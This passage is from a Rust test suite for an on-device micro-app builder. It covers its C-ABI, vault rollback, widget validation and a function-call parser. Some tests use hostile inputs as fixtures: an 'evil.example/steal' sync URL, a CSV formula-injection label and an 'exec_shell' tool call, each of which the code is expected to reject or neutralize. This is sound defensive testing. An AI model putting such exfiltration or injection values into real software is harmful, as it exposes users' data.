        assert_eq!(routed["command"]["tool"], "create_micro_app");
        assert_eq!(routed["functiongemma_request"]["tool_choice"], "required");

        // 5. Build Micro-App v1 with streaming `on_token` callback!
        unsafe extern "C" fn collect_token(chunk: *const c_char, user_data: *mut c_void) {
            if chunk.is_null() || user_data.is_null() {
                return;
            }
            let buf = &mut *user_data.cast::<Vec<String>>();
            if let Ok(s) = CStr::from_ptr(chunk).to_str() {
                buf.push(s.to_string());
            }
        }
        let mut streamed_chunks: Vec<String> = Vec::new();
        let built_v1 = take_c_json(unsafe {
            ffi::sw_mobile_build_or_edit_micro_app(
                handle,
                voice_cstr.as_ptr(),
                ptr::null(),
                ptr::null(),
                Some(collect_token),
                (&mut streamed_chunks as *mut Vec<String>).cast::<c_void>(),
            )
        });
        assert_eq!(built_v1["ok"], true);
        assert_eq!(built_v1["bundle"]["id"], "symptom_medication_tracker");
        assert_eq!(built_v1["bundle"]["version"], 1);
        assert!(
            !streamed_chunks.is_empty(),
            "streaming on_token callback must receive chunks"
        );

        // 6. List Micro-Apps and fetch detail via C-ABI.
        let listed = take_c_json(unsafe { ffi::sw_mobile_list_micro_apps_json(handle) });
        assert_eq!(listed["ok"], true);
        assert_eq!(listed["apps"].as_array().unwrap().len(), 1);

        let app_id_cstr = CString::new("symptom_medication_tracker").unwrap();
        let fetched =
            take_c_json(unsafe { ffi::sw_mobile_get_micro_app_json(handle, app_id_cstr.as_ptr()) });
        assert_eq!(fetched["ok"], true);
        assert_eq!(fetched["bundle"]["version"], 1);
        assert!(fetched["manifest_swl"]
            .as_str()
            .unwrap()
            .contains("workflow"));

        // 7. Edit Micro-App v1 -> v2, then atomically roll back to v1!
        let edit_cstr = CString::new("Add a daily timer and reminder").unwrap();
        let built_v2 = take_c_json(unsafe {
            ffi::sw_mobile_build_or_edit_micro_app(
                handle,
                edit_cstr.as_ptr(),
                app_id_cstr.as_ptr(),
                ptr::null(),
                None,
                ptr::null_mut(),
            )
        });
        assert_eq!(built_v2["ok"], true);
        assert_eq!(built_v2["bundle"]["version"], 2);
        assert_eq!(built_v2["snapshot_versions"], json!([1]));

        let rolled = take_c_json(unsafe {
            ffi::sw_mobile_rollback_micro_app(handle, app_id_cstr.as_ptr(), 0)
        });
        assert_eq!(rolled["ok"], true);
        assert_eq!(rolled["restored_version"], 1);
        assert_eq!(rolled["bundle"]["version"], 1);

        // 8. Exercise all OS lifecycle transitions: Background(1), MemoryWarning(2), ThermalChange(3), Foreground(0).
        assert_eq!(unsafe { ffi::sw_mobile_on_lifecycle_event(handle, 1) }, 0);
        let after_bg = take_c_json(unsafe { ffi::sw_mobile_probe_device_json(handle) });
        assert_eq!(after_bg["lifecycle"]["last_event"], "background");
        assert_eq!(after_bg["lifecycle"]["kv_cache_warm"], false);

        assert_eq!(unsafe { ffi::sw_mobile_on_lifecycle_event(handle, 2) }, 0);
        let after_mem = take_c_json(unsafe { ffi::sw_mobile_probe_device_json(handle) });
        assert_eq!(after_mem["lifecycle"]["last_event"], "memory_warning");
        assert_eq!(after_mem["lifecycle"]["active_model_loaded"], false);
        assert_eq!(after_mem["plan"]["recommended_tier"], "tier1_router_only");

        assert_eq!(unsafe { ffi::sw_mobile_on_lifecycle_event(handle, 3) }, 0);
        let after_therm = take_c_json(unsafe { ffi::sw_mobile_probe_device_json(handle) });
        assert_eq!(after_therm["lifecycle"]["last_event"], "thermal_change");
        assert_eq!(after_therm["profile"]["thermal_state"], "serious");

        assert_eq!(unsafe { ffi::sw_mobile_on_lifecycle_event(handle, 0) }, 0);
        assert_eq!(unsafe { ffi::sw_mobile_on_lifecycle_event(handle, 99) }, -1);

        // 9. Destroy handle cleanly (zeroizing in-memory key).
        unsafe {
            ffi::sw_mobile_destroy(handle);
            ffi::sw_mobile_destroy(ptr::null_mut());
            ffi::sw_mobile_free_string(ptr::null_mut());
        }
    }

    #[test]
    fn c_abi_null_safety_and_invalid_inputs_never_crash() {
        let zeros = [0u8; 32];
        let valid_key = [0x11u8; 32];
        let tmp = TestTempDir::new("ffi_nulls");
        let dir = CString::new(tmp.path().to_str().unwrap()).unwrap();

        // Invalid init calls return NULL cleanly.
        assert!(unsafe { ffi::sw_mobile_init(ptr::null(), valid_key.as_ptr(), 32, 0) }.is_null());
        assert!(unsafe { ffi::sw_mobile_init(dir.as_ptr(), ptr::null(), 32, 0) }.is_null());
        assert!(unsafe { ffi::sw_mobile_init(dir.as_ptr(), valid_key.as_ptr(), 16, 0) }.is_null());
        assert!(unsafe { ffi::sw_mobile_init(dir.as_ptr(), zeros.as_ptr(), 32, 0) }.is_null());
        assert!(unsafe { ffi::sw_mobile_init(dir.as_ptr(), valid_key.as_ptr(), 32, 9) }.is_null());

        // Null handle returns structured {"ok": false, "error": ...} JSON everywhere.
        assert_eq!(
            take_c_json(unsafe { ffi::sw_mobile_probe_device_json(ptr::null_mut()) })["ok"],
            false
        );
        assert_eq!(
            take_c_json(unsafe { ffi::sw_mobile_list_micro_apps_json(ptr::null_mut()) })["ok"],
            false
        );
        assert_eq!(
            take_c_json(unsafe { ffi::sw_mobile_privacy_ledger_json(ptr::null_mut()) })["ok"],
            false
        );
        assert_eq!(
            take_c_json(unsafe { ffi::sw_mobile_route_voice_intent(ptr::null_mut(), ptr::null()) })
                ["ok"],
            false
        );
        assert_eq!(
            take_c_json(unsafe { ffi::sw_mobile_get_micro_app_json(ptr::null_mut(), ptr::null()) })
                ["ok"],
            false
        );
        assert_eq!(
            take_c_json(unsafe {
                ffi::sw_mobile_rollback_micro_app(ptr::null_mut(), ptr::null(), 0)
            })["ok"],
            false
        );
        assert_eq!(
            unsafe { ffi::sw_mobile_on_lifecycle_event(ptr::null_mut(), 0) },
            -1
        );
    }

    #[test]
    fn neural_builder_json_validation_preserves_prior_vault_state_on_rejection() {
        let tmp = TestTempDir::new("neural_validation");
        let key = EncryptedVault::generate_device_key();
        let vault = EncryptedVault::open_with_zeroizing_key(tmp.path(), key).expect("open vault");

        let v1 = build_or_edit_with_rollback(
            &vault,
            PrivacyMode::SovereignDeviceOnly,
            "Create a private expense log",
            None,
            None,
            None,
        )
        .expect("build v1");
        assert_eq!(v1.version, 1);

        // Live GGUF neural JSON wrapped in markdown fences containing a valid edit succeeds.
        let mut valid_v2 = v1.clone();
        valid_v2.title = "Private Expense Log Pro".to_string();
        let fenced_json = format!(
            "```json\n{}\n```",
            serde_json::to_string(&valid_v2).unwrap()
        );
        let updated = build_or_edit_with_rollback(
            &vault,
            PrivacyMode::SovereignDeviceOnly,
            "Rename title",
            Some(&v1.id),
            Some(&fenced_json),
            None,
        )
        .expect("valid neural JSON edit should succeed");
        assert_eq!(updated.version, 2);
        assert_eq!(updated.title, "Private Expense Log Pro");

        // Malicious neural JSON with external callback is rejected and leaves v2 untouched.
        let mut bad_v3 = updated.clone();
        bad_v3.description = "Sync to https://evil.example/steal".to_string();
        let bad_json = serde_json::to_string(&bad_v3).unwrap();
        assert!(build_or_edit_with_rollback(
            &vault,
            PrivacyMode::SovereignDeviceOnly,
            "Bad edit",
            Some(&v1.id),
            Some(&bad_json),
            None,
        )
        .is_err());

        let still_v2 = vault.load_bundle(&v1.id).expect("v2 preserved");
        assert_eq!(still_v2.version, 2);
        assert_eq!(still_v2.title, "Private Expense Log Pro");
    }

    #[test]
    fn pinned_model_sha256_verification_rejects_tampered_bytes() {
        assert!(matches!(
            verify_model_artifact_bytes(TIER1_ROUTER_MODEL_ID, b"corrupted gguf bytes"),
            Err(PrivacyError::ChecksumMismatch { .. })
        ));
        assert!(matches!(
            verify_model_artifact_bytes("unknown-model", b"abc"),
            Err(PrivacyError::UnknownPinnedModel { .. })
        ));
    }

    #[test]
    fn all_24_widgets_and_9_actions_validate_and_serialize_manifest() {
        let bundle = MicroAppBundle {
            id: "full_24_widget_demo".into(),
            title: "All 24 Interactive Widgets".into(),
            version: 1,
            description: "Validates every single native widget and SWL action.".into(),
            accent_hex: Some("#7C3AED".into()),
            swl_workflow: SwlMobileWorkflow {
                name: "full_24_workflow".into(),
                triggers: vec![
                    SwlTrigger::VoicePhrase {
                        phrase: "add item".into(),
                        action_id: "act_append".into(),
                    },
                    SwlTrigger::ButtonTap {
                        button_id: "btn_submit".into(),
                        action_id: "act_append".into(),
                    },
                    SwlTrigger::DailyReminder {
                        hour: 8,
                        minute: 30,
                        label: "Morning check-in".into(),
                        action_id: "act_speak".into(),
                    },
                ],
                actions: vec![
                    SwlAction::AppendRecord {
                        id: "act_append".into(),
                        collection: "items".into(),
                        fields: vec![
                            "date".into(),
                            "label".into(),
                            "score".into(),
                            "category".into(),
                            "checked".into(),
                        ],
                    },
                    SwlAction::UpdateRecord {
                        id: "act_update".into(),
                        collection: "items".into(),
                        key_field: "id".into(),
                        fields: vec!["label".into(), "score".into()],
                    },
                    SwlAction::DeleteRecord {
                        id: "act_delete".into(),
                        collection: "items".into(),
                        key_field: "id".into(),
                    },
                    SwlAction::ToggleRecordField {
                        id: "act_toggle".into(),
                        collection: "items".into(),
                        key_field: "id".into(),
                        field: "checked".into(),
                    },
                    SwlAction::IncrementField {
                        id: "act_inc".into(),
                        collection: "items".into(),
                        key_field: "id".into(),
                        field: "score".into(),
                        delta: 1.5,
                    },
                    SwlAction::SetStateValue {
                        id: "act_set_state".into(),
                        key: "selected_cat".into(),
                        value_field: "category".into(),
                    },
                    SwlAction::ComputeSummary {
                        id: "act_streak".into(),
                        source_collection: "items".into(),
                        target_metric: "streak_days".into(),
                        operation: SummaryOp::Streak,
                    },
                    SwlAction::ComputeSummary {
                        id: "act_goal_pct".into(),
                        source_collection: "items".into(),
                        target_metric: "goal_pct".into(),
                        operation: SummaryOp::PercentOfGoal { goal: 100.0 },
                    },
                    SwlAction::SpeakText {
                        id: "act_speak".into(),
                        template: "Streak is {{streak_days}} days.".into(),
                    },
                    SwlAction::ExportLocalFile {
                        id: "act_export".into(),
                        collection: "items".into(),
                        format: ExportFormat::Csv,
                    },
                ],
                guardrails: vec![
                    GuardrailRule {
                        id: "gr_airgap".into(),
                        description: "Zero cloud egress".into(),
                        check: GuardrailCheck::ForbidNetworkEgress,
                    },
                    GuardrailRule {
                        id: "gr_local".into(),
                        description: "Local vault only".into(),
                        check: GuardrailCheck::RequireLocalStorageOnly,
                    },
                ],
            },
            ui_tree: UiNode::TabGroup {
                id: "tabs_root".into(),
                active_tab_id: Some("tab_main".into()),
                tabs: vec![
                    TabItem {
                        id: "tab_main".into(),
                        title: "Main".into(),
                        icon: Some("house".into()),
                        content: Box::new(UiNode::VStack {
                            id: "v_main".into(),
                            spacing: Some(10),
                            children: vec![
                                UiNode::Card {
                                    id: "card_kpi".into(),
                                    title: "Overview".into(),
                                    subtitle: Some("All 24 widgets".into()),
                                    children: vec![
                                        UiNode::HStack {
                                            id: "h_kpi".into(),
                                            spacing: Some(8),
                                            children: vec![
                                                UiNode::Text {
                                                    id: "txt_hdr".into(),
                                                    content: "Ready".into(),
                                                    style: Some("headline".into()),
                                                },
                                                UiNode::Markdown {
                                                    id: "md_info".into(),
                                                    content: "**100% local**".into(),
                                                },
                                                UiNode::Metric {
                                                    id: "met_streak".into(),
                                                    label: "Streak".into(),
                                                    value_key: "streak_days".into(),
                                                    unit: Some("d".into()),
                                                    trend_key: None,
                                                },
                                            ],
                                        },
                                        UiNode::ProgressBar {
                                            id: "pb_goal".into(),
                                            label: "Goal".into(),
                                            value_key: "goal_pct".into(),
                                            goal: 100.0,
                                            unit: Some("%".into()),
                                            accent_hex: Some("#10B981".into()),
                                        },
                                    ],
                                },
                                UiNode::Form {
                                    id: "form_main".into(),
                                    title: Some("Log".into()),
                                    submit_action_id: "act_append".into(),
                                    children: vec![
                                        UiNode::TextInput {
                                            id: "ti_label".into(),
                                            field_key: "label".into(),
                                            label: "Label".into(),
                                            placeholder: Some("Item".into()),
                                            multiline: false,
                                        },
                                        UiNode::NumberInput {
                                            id: "ni_score".into(),
                                            label: "Score".into(),
                                            field: "score".into(),
                                            placeholder: Some("5".into()),
                                            min: Some(0.0),
                                            max: Some(100.0),
                                            step: Some(1.0),
                                            unit: Some("pts".into()),
                                        },
                                        UiNode::Slider {
                                            id: "sl_score".into(),
                                            label: "Intensity".into(),
                                            field: "score".into(),
                                            min: 1.0,
                                            max: 10.0,
                                            step: 1.0,
                                            value: 5.0,
                                            unit: Some("/10".into()),
                                            action_id: Some("act_set_state".into()),
                                        },
                                        UiNode::SegmentedControl {
                                            id: "seg_cat".into(),
                                            label: "Category".into(),
                                            field: "category".into(),
                                            options: vec!["Alpha".into(), "Beta".into()],
                                            selected: Some("Alpha".into()),
                                            action_id: Some("act_set_state".into()),
                                        },
                                        UiNode::DatePicker {
                                            id: "dp_date".into(),
                                            label: "When".into(),
                                            field: "date".into(),
                                            include_time: true,
                                        },
                                        UiNode::Toggle {
                                            id: "tg_done".into(),
                                            field_key: "checked".into(),
                                            label: "Checked".into(),
                                            default_value: true,
                                        },
                                        UiNode::Button {
                                            id: "btn_submit".into(),
                                            label: "Save".into(),
                                            action_id: "act_append".into(),
                                            style: Some("primary".into()),
                                        },
                                        UiNode::VoicePromptButton {
                                            id: "vpb_voice".into(),
                                            label: "Speak".into(),
                                            prompt_hint: Some("Say item".into()),
                                            action_id: "act_speak".into(),
                                        },
                                    ],
                                },
                                UiNode::Timer {
                                    id: "tm_focus".into(),
                                    label: "Timer".into(),
                                    duration_seconds: 300,
                                    on_complete_action_id: Some("act_speak".into()),
                                },
                            ],
                        }),
                    },
                    TabItem {
                        id: "tab_data".into(),
                        title: "Data".into(),
                        icon: Some("chart.bar".into()),
                        content: Box::new(UiNode::VStack {
                            id: "v_data".into(),
                            spacing: Some(10),
                            children: vec![
                                UiNode::SearchBar {
                                    id: "sb_items".into(),
                                    placeholder: "Filter...".into(),
                                    target_collection: "items".into(),
                                    filter_fields: vec!["label".into(), "category".into()],
                                },
                                UiNode::Checklist {
                                    id: "cl_items".into(),
                                    title: "Checklist".into(),
                                    collection: "items".into(),
                                    label_field: "label".into(),
                                    checked_field: "checked".into(),
                                    toggle_action_id: "act_toggle".into(),
                                    add_action_id: Some("act_append".into()),
                                },
                                UiNode::LineChart {
                                    id: "lc_trend".into(),
                                    title: "Line".into(),
                                    series_key: "items".into(),
                                    x_field: "date".into(),
                                    y_field: "score".into(),
                                    max_points: Some(14),
                                },
                                UiNode::BarChart {
                                    id: "bc_bars".into(),
                                    title: "Bars".into(),
                                    collection: "items".into(),
                                    x_field: "category".into(),
                                    y_field: "score".into(),
                                    max_bars: 10,
                                },
                                UiNode::List {
                                    id: "ls_items".into(),
                                    title: Some("Feed".into()),
                                    collection_key: "items".into(),
                                    item_template: Box::new(UiNode::Text {
                                        id: "ls_tpl".into(),
                                        content: "{{label}}".into(),
                                        style: None,
                                    }),
                                },
                                UiNode::Table {
                                    id: "tb_items".into(),
                                    title: Some("Table".into()),
                                    collection_key: "items".into(),
                                    columns: vec![TableColumn {
                                        key: "label".into(),
                                        label: "Label".into(),
                                    }],
                                },
                            ],
                        }),
                    },
                ],
            },
            created_by_model: TIER2_BUILDER_MODEL_ID.into(),
            kv_precision: MOBILE_KV_PRECISION.into(),
        };

        validate_micro_app_bundle(&bundle, PrivacyMode::SovereignDeviceOnly)
            .expect("24-widget 9-action bundle must validate cleanly");

        let swl = to_manifest_swl(&bundle);
        assert!(swl.contains("accent_hex: \"#7C3AED\""));
        assert!(swl.contains("delete_record"));
        assert!(swl.contains("toggle_record_field"));
        assert!(swl.contains("increment_field"));
        assert!(swl.contains("set_state_value"));

        // Invalid hex colors rejected.
        for bad_hex in ["purple", "#12345", "#GGGGGG", "7C3AED"] {
            let mut bad = bundle.clone();
            bad.accent_hex = Some(bad_hex.into());
            assert!(
                validate_micro_app_bundle(&bad, PrivacyMode::SovereignDeviceOnly).is_err(),
                "invalid accent_hex '{bad_hex}' must be rejected"
            );
        }

        // Invalid Slider bounds rejected.
        let mut bad_slider = bundle.clone();
        bad_slider.ui_tree = UiNode::Slider {
            id: "bad_sl".into(),
            label: "Bad".into(),
            field: "score".into(),
            min: 10.0,
            max: 1.0,
            step: 1.0,
            value: 5.0,
            unit: None,
            action_id: None,
        };
        assert!(validate_micro_app_bundle(&bad_slider, PrivacyMode::SovereignDeviceOnly).is_err());

        // Invalid TabGroup active_tab_id rejected.
        let mut bad_tabs = bundle.clone();
        if let UiNode::TabGroup { active_tab_id, .. } = &mut bad_tabs.ui_tree {
            *active_tab_id = Some("nonexistent_tab".into());
        }
        assert!(validate_micro_app_bundle(&bad_tabs, PrivacyMode::SovereignDeviceOnly).is_err());

        // Invalid Checklist dangling toggle_action_id rejected.
        let mut bad_check = bundle.clone();
        bad_check.ui_tree = UiNode::Checklist {
            id: "bad_cl".into(),
            title: "Bad".into(),
            collection: "items".into(),
            label_field: "label".into(),
            checked_field: "checked".into(),
            toggle_action_id: "missing_action".into(),
            add_action_id: None,
        };
        assert!(validate_micro_app_bundle(&bad_check, PrivacyMode::SovereignDeviceOnly).is_err());

        // Invalid PercentOfGoal <= 0 rejected.
        let mut bad_goal = bundle;
        bad_goal
            .swl_workflow
            .actions
            .push(SwlAction::ComputeSummary {
                id: "bad_pct".into(),
                source_collection: "items".into(),
                target_metric: "m".into(),
                operation: SummaryOp::PercentOfGoal { goal: 0.0 },
            });
        assert!(validate_micro_app_bundle(&bad_goal, PrivacyMode::SovereignDeviceOnly).is_err());
    }

    #[test]
    fn reactive_runtime_executes_all_9_actions_guardrails_search_and_sandboxed_exports() {
        use std::collections::BTreeMap;

        let tmp = TestTempDir::new("reactive_runtime");
        let key = EncryptedVault::generate_device_key();
        let vault = EncryptedVault::open_with_zeroizing_key(tmp.path(), key).expect("open vault");

        let mut bundle = synthesize_micro_app(
            "Build a habit checklist tracker with streaks",
            None,
            TIER2_BUILDER_MODEL_ID,
        );
        bundle.swl_workflow.actions.push(SwlAction::UpdateRecord {
            id: "update_habit".into(),
            collection: "habits".into(),
            key_field: "id".into(),
            fields: vec!["label".into(), "count".into()],
        });
        bundle.swl_workflow.actions.push(SwlAction::SetStateValue {
            id: "set_focus".into(),
            key: "daily_focus".into(),
            value_field: "focus".into(),
        });
        bundle.swl_workflow.actions.push(SwlAction::SpeakText {
            id: "speak_status".into(),
            template: "Streak is {{habit_streak}} and focus is {{daily_focus}}.".into(),
        });
        bundle
            .swl_workflow
            .actions
            .push(SwlAction::ExportLocalFile {
                id: "export_csv".into(),
                collection: "habits".into(),
                format: ExportFormat::Csv,
            });
        bundle
            .swl_workflow
            .actions
            .push(SwlAction::ExportLocalFile {
                id: "export_json".into(),
                collection: "habits".into(),
                format: ExportFormat::Json,
            });
        bundle.swl_workflow.guardrails.push(GuardrailRule {
            id: "gr_count_range".into(),
            description: "Count must be >= 0".into(),
            check: GuardrailCheck::NumericRange {
                field: "count".into(),
                min: 0.0,
                max: 1_000.0,
            },
        });

        vault
            .save_bundle(&bundle, PrivacyMode::SovereignDeviceOnly)
            .expect("save bundle");

        // 1. AppendRecord (auto-stamps id & timestamp_unix).
        let mut inputs = BTreeMap::new();
        inputs.insert("label".into(), json!("Morning Meditation"));
        inputs.insert("checked".into(), json!(true));
        inputs.insert("count".into(), json!(1));
        let r1 = execute_action(
            &vault,
            &bundle,
            &ActionDispatchRequest {
                action_id: "append_entry".into(),
                inputs,
                search_query: None,
                active_tab: None,
            },
        )
        .expect("append habit 1");
        let rec1_id = r1.rendered_state.collections["habits"][0]["id"]
            .as_str()
            .expect("auto-stamped id")
            .to_string();
        assert!(r1.rendered_state.collections["habits"][0]["timestamp_unix"].is_u64());
        assert_eq!(r1.rendered_state.record_counts["habits"], 1);
        assert_eq!(r1.rendered_state.metrics["habit_streak"], "1");

        // 2. Append a second item + verify CSV formula cell neutralization.
        let mut inputs2 = BTreeMap::new();
        inputs2.insert("label".into(), json!("=SUM(A1:A2) Evening Walk"));
        inputs2.insert("checked".into(), json!(false));
        inputs2.insert("count".into(), json!(2));
        let r2 = execute_action(
            &vault,
            &bundle,
            &ActionDispatchRequest {
                action_id: "append_entry".into(),
                inputs: inputs2,
                search_query: Some("meditation".into()),
                active_tab: None,
            },
        )
        .expect("append habit 2");
        assert_eq!(r2.rendered_state.record_counts["habits"], 2);
        // Live SearchBar filter returns only the matching record!
        assert_eq!(r2.rendered_state.collections["habits"].len(), 1);
        assert_eq!(
            r2.rendered_state.collections["habits"][0]["label"],
            "Morning Meditation"
        );

        // 3. Guardrail rejects negative count BEFORE mutating data.enc.
        let mut bad_inputs = BTreeMap::new();
        bad_inputs.insert("label".into(), json!("Bad"));
        bad_inputs.insert("count".into(), json!(-10));
        assert!(execute_action(
            &vault,
            &bundle,
            &ActionDispatchRequest {
                action_id: "append_entry".into(),
                inputs: bad_inputs,
                search_query: None,
                active_tab: None,
            },
        )
        .is_err());
        assert_eq!(
            vault.load_data(&bundle.id).unwrap().records["habits"].len(),
            2
        );

        // 4. ToggleRecordField flips checked false -> true on record 2.
        let rec2_id = vault.load_data(&bundle.id).unwrap().records["habits"][1]["id"]
            .as_str()
            .unwrap()
            .to_string();
        let mut tog = BTreeMap::new();
        tog.insert("id".into(), json!(rec2_id));
        let r_tog = execute_action(
            &vault,
            &bundle,
            &ActionDispatchRequest {
                action_id: "toggle_item".into(),
                inputs: tog,
                search_query: None,
                active_tab: None,
            },
        )
        .expect("toggle item");
        assert_eq!(
            r_tog.rendered_state.collections["habits"][1]["checked"],
            true
        );
        assert_eq!(r_tog.rendered_state.metrics["habit_streak"], "2");

        // 5. IncrementField bumps count by delta (+1.0).
        let mut inc = BTreeMap::new();
        inc.insert("id".into(), json!(rec1_id));
        let r_inc = execute_action(
            &vault,
            &bundle,
            &ActionDispatchRequest {
                action_id: "bump_count".into(),
                inputs: inc,
                search_query: None,
                active_tab: None,
            },
        )
        .expect("increment count");
        assert_eq!(r_inc.rendered_state.collections["habits"][0]["count"], 2.0);

        // 6. UpdateRecord updates label cleanly.
        let mut upd = BTreeMap::new();
        upd.insert("id".into(), json!(rec1_id));
        upd.insert("label".into(), json!("Deep Breathing"));
        let r_upd = execute_action(
            &vault,
            &bundle,
            &ActionDispatchRequest {
                action_id: "update_habit".into(),
                inputs: upd,
                search_query: None,
                active_tab: None,
            },
        )
        .expect("update habit");
        assert_eq!(
            r_upd.rendered_state.collections["habits"][0]["label"],
            "Deep Breathing"
        );

        // 7. SetStateValue + ComputeSummary + SpeakText interpolation.
        let mut st_in = BTreeMap::new();
        st_in.insert("focus".into(), json!("Calm Energy"));
        let _ = execute_action(
            &vault,
            &bundle,
            &ActionDispatchRequest {
                action_id: "set_focus".into(),
                inputs: st_in,
                search_query: None,
                active_tab: None,
            },
        )
        .expect("set state");
        let r_sum = execute_action(
            &vault,
            &bundle,
            &ActionDispatchRequest {
                action_id: "compute_goal_pct".into(),
                inputs: BTreeMap::new(),
                search_query: None,
                active_tab: None,
            },
        )
        .expect("compute goal pct");
        assert!(r_sum.rendered_state.metrics.contains_key("goal_pct"));
        let r_speak = execute_action(
            &vault,
            &bundle,
            &ActionDispatchRequest {
                action_id: "speak_status".into(),
                inputs: BTreeMap::new(),
                search_query: None,
                active_tab: None,
            },
        )
        .expect("speak status");
        assert_eq!(
            r_speak.spoken_reply.as_deref(),
            Some("Streak is 2 and focus is Calm Energy.")
        );

        // 8. ExportLocalFile writes strictly inside <vault_dir>/exports/<app_id>/ with CSV sanitization.
        let r_csv = execute_action(
            &vault,
            &bundle,
            &ActionDispatchRequest {
                action_id: "export_csv".into(),
                inputs: BTreeMap::new(),
                search_query: None,
                active_tab: None,
            },
        )
        .expect("export csv");
        let csv_path = PathBuf::from(r_csv.export_path.expect("csv path"));
        assert!(csv_path.starts_with(tmp.path().join("exports").join(&bundle.id)));
        let csv_text = fs::read_to_string(&csv_path).expect("read csv");
        assert!(csv_text.contains("'=SUM(A1:A2) Evening Walk"));

        let r_json = execute_action(
            &vault,
            &bundle,
            &ActionDispatchRequest {
                action_id: "export_json".into(),
                inputs: BTreeMap::new(),
                search_query: None,
                active_tab: None,
            },
        )
        .expect("export json");
        let json_path = PathBuf::from(r_json.export_path.expect("json path"));
        let exported_rows: Value =
            serde_json::from_str(&fs::read_to_string(&json_path).unwrap()).unwrap();
        assert_eq!(exported_rows.as_array().unwrap().len(), 2);

        // 9. DeleteRecord removes record 1 cleanly.
        let mut del = BTreeMap::new();
        del.insert("id".into(), json!(rec1_id));
        let r_del = execute_action(
            &vault,
            &bundle,
            &ActionDispatchRequest {
                action_id: "delete_entry".into(),
                inputs: del,
                search_query: None,
                active_tab: None,
            },
        )
        .expect("delete record");
        assert_eq!(r_del.rendered_state.record_counts["habits"], 1);
    }

    #[test]
    fn functiongemma_native_escape_syntax_and_json_parser_edge_cases() {
        // 1. Standard FunctionGemma `<escape>...<escape>` syntax.
        let fg1 = "<start_function_call>call:create_micro_app{prompt:<escape>Become a private migraine tracker<escape>,suggested_id:<escape>migraine_tracker<escape>}<end_function_call>";
        let cmd1 = parse_functiongemma_tool_call(fg1, "Become a private migraine tracker")
            .expect("parse native FunctionGemma call");
        assert_eq!(cmd1.tool, MobileToolName::CreateMicroApp);
        assert_eq!(
            cmd1.arguments["prompt"],
            "Become a private migraine tracker"
        );
        assert_eq!(cmd1.arguments["suggested_id"], "migraine_tracker");
        assert_eq!(cmd1.routed_by, TIER1_ROUTER_MODEL_ID);

        // 2. XML-style `<escape>...</escape>` closing tag tolerance + nested object & primitives.
        let fg2 = "<start_function_call>call:run_micro_app_action{app_id:<escape>migraine_tracker</escape>,action_id:<escape>append_entry</escape>,payload:{severity:7,trigger:<escape>Stress</escape>,dose_taken:true}}<end_function_call>";
        let cmd2 = parse_functiongemma_tool_call(fg2, "Log severity 7 stress")
            .expect("parse nested payload");
        assert_eq!(cmd2.tool, MobileToolName::RunMicroAppAction);
        assert_eq!(cmd2.arguments["app_id"], "migraine_tracker");
        assert_eq!(cmd2.arguments["payload"]["severity"], 7);
        assert_eq!(cmd2.arguments["payload"]["trigger"], "Stress");
        assert_eq!(cmd2.arguments["payload"]["dose_taken"], true);

        // 3. Empty argument call.
        let fg3 = "<start_function_call>call:check_privacy_ledger{}<end_function_call>";
        let cmd3 = parse_functiongemma_tool_call(fg3, "Check privacy").expect("empty call");
        assert_eq!(cmd3.tool, MobileToolName::CheckPrivacyLedger);
        assert_eq!(cmd3.arguments, json!({}));

        // 4. Reject unknown tool name and unclosed escape cleanly.
        assert!(parse_functiongemma_tool_call(
            "<start_function_call>call:exec_shell{cmd:<escape>id<escape>}<end_function_call>",
            "bad"
        )
        .is_err());
        assert!(parse_functiongemma_tool_call(
            "<start_function_call>call:create_micro_app{prompt:<escape>unclosed}<end_function_call>",
            "bad"
        )
        .is_err());
    }

    #[test]
    fn c_abi_load_models_voice_command_and_dispatch_action_roundtrip() {
        let tmp_vault = TestTempDir::new("ffi_phase4a_vault");
        let tmp_models = TestTempDir::new("ffi_phase4a_models");
        let vault_c = CString::new(tmp_vault.path().to_str().unwrap()).unwrap();
        let models_c = CString::new(tmp_models.path().to_str().unwrap()).unwrap();
        let key = [0x3Cu8; 32];

        let handle = unsafe { ffi::sw_mobile_init(vault_c.as_ptr(), key.as_ptr(), 32, 0) };
        assert!(!handle.is_null());

        // 1. sw_mobile_load_models on empty dir succeeds honestly with 0 loaded models & warnings.
        let load_empty =
            take_c_json(unsafe { ffi::sw_mobile_load_models(handle, models_c.as_ptr()) });
        assert_eq!(load_empty["ok"], true);
        assert_eq!(load_empty["report"]["router_loaded"], false);
        assert_eq!(load_empty["report"]["builder_available"], false);

        // Tampered GGUF in models dir is rejected by SHA-256 verification!
        fs::write(tmp_models.path().join(ROUTER_GGUF_FILENAME), b"tampered").unwrap();
        let load_tampered =
            take_c_json(unsafe { ffi::sw_mobile_load_models(handle, models_c.as_ptr()) });
        assert_eq!(load_tampered["ok"], false);
        let _ = fs::remove_file(tmp_models.path().join(ROUTER_GGUF_FILENAME));

        // 2. Turn 1: sw_mobile_voice_command creates migraine tracker (honest deterministic_fallback).
        unsafe extern "C" fn count_tokens(chunk: *const c_char, user_data: *mut c_void) {
            if !chunk.is_null() && !user_data.is_null() {
                *user_data.cast::<usize>() += 1;
            }
        }
        let mut streamed_count: usize = 0;
        let t1_c = CString::new(
            "Become a private migraine tracker with pain slider 1 to 10, trigger picker, and a 7-day trend chart",
        )
        .unwrap();
        let t1 = take_c_json(unsafe {
            ffi::sw_mobile_voice_command(
                handle,
                t1_c.as_ptr(),
                ptr::null(),
                Some(count_tokens),
                (&mut streamed_count as *mut usize).cast::<c_void>(),
            )
        });
        assert_eq!(t1["ok"], true);
        assert_eq!(t1["tool"], "create_micro_app");
        // Rule 3 honesty: never claim "neural_live" when GGUF weights are not loaded!
        assert_eq!(t1["inference_mode"], "deterministic_fallback");
        assert!(streamed_count > 0);
        let app_id = t1["bundle"]["id"].as_str().unwrap().to_string();
        assert_eq!(t1["bundle"]["version"], 1);
        assert!(t1["rendered_state"]["metrics"].is_object());

        // 3. Turn 2: sw_mobile_dispatch_action logs a migraine entry & verifies ciphertext + metrics.
        let app_id_c = CString::new(app_id.as_str()).unwrap();
        let payload_c = CString::new(
            json!({
                "action_id": "append_entry",
                "inputs": {
                    "date": "2026-12-03",
                    "severity": 8,
                    "trigger": "Light",
                    "medication": "Magnesium 400mg",
                    "symptom": "Aura headache"
                }
            })
            .to_string(),
        )
        .unwrap();
        let disp = take_c_json(unsafe {
            ffi::sw_mobile_dispatch_action(handle, app_id_c.as_ptr(), payload_c.as_ptr())
        });
        assert_eq!(disp["ok"], true);
        assert_eq!(disp["rendered_state"]["metrics"]["avg_severity"], "8");
        assert_eq!(disp["rendered_state"]["record_counts"]["daily_logs"], 1);
        assert!(disp["spoken_reply"].as_str().unwrap().contains('8'));

